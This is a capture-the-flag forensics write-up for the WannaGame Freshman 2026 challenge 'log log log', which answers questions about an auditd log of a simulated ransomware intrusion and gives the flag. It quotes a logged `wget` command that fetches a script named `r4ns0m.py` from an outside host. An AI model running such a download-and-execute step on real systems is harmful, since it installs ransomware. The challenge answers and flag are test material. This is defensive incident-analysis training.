# WannaGame_Freshman_2026 - log log log

Bài toán cung cấp hệ thống giám sát Linux Audit `audit.log`.

Kết nối với server bằng `nc <IP> <PORT>`

### Q1. What was the source IP address of the successful SSH login?
```
> 10.81.3.1
Correct!
```
Dựa vào dòng log

<img width="1339" height="61" alt="image" src="https://github.com/user-attachments/assets/acc1f2ef-6d00-4c0b-b2f4-35920c0b8c63" />

### Q2. Which user account successfully logged in via SSH?
```
> ubuntu
Correct!
```

Dòng log giống với Q1, biết được trường `acct="ubuntu"`

### Q3. What full URL was passed to the wget command?
```
> http://172.22.85.56:8000/r4ns0m.py
Correct!
```

Tìm `wget` trong log, thu được dòng `type=EXECVE msg=audit(1796403124.703:681): argc=2 a0="wget" a1="http://172.22.85.56:8000/r4ns0m.py"`

### Q4. A malicious Python script was executed. What was the PID of the process that ran it?
```
> 6192
Correct!
```
<img width="1358" height="113" alt="image" src="https://github.com/user-attachments/assets/d19301de-ae76-4e8b-825b-e0e341988331" />

Cả 2 dòng đều cùng một sự kiện vì cùng có mã định danh `msg=audit(1796403131.878:684)`, tiến trình `python3.12` có PID=6192 nên suy ra được đáp án.

### Q5. A file on the Desktop was renamed. What were its original and new filenames?
```
> baitapvenha.txt,baitapvenha.txt.locked
Correct!
```

<img width="1342" height="105" alt="image" src="https://github.com/user-attachments/assets/d09a11d4-153f-44af-8992-fa1c240b0018" />

### Q6. The Python process created another file on the Desktop. What was its filename?

Nhìn vào các dòng log, tiến trình `python3.12` đã tạo ra  `duahettienday.txt`
<img width="1348" height="196" alt="image" src="https://github.com/user-attachments/assets/a840f352-5f59-4215-b8b3-d4f52fe2e2d2" />

```
> duahettienday.txt
Correct!

Challenge complete!
Flag: W1{auditd_log_1s_us3ful_f0r_SOC_r1gh7?}
```

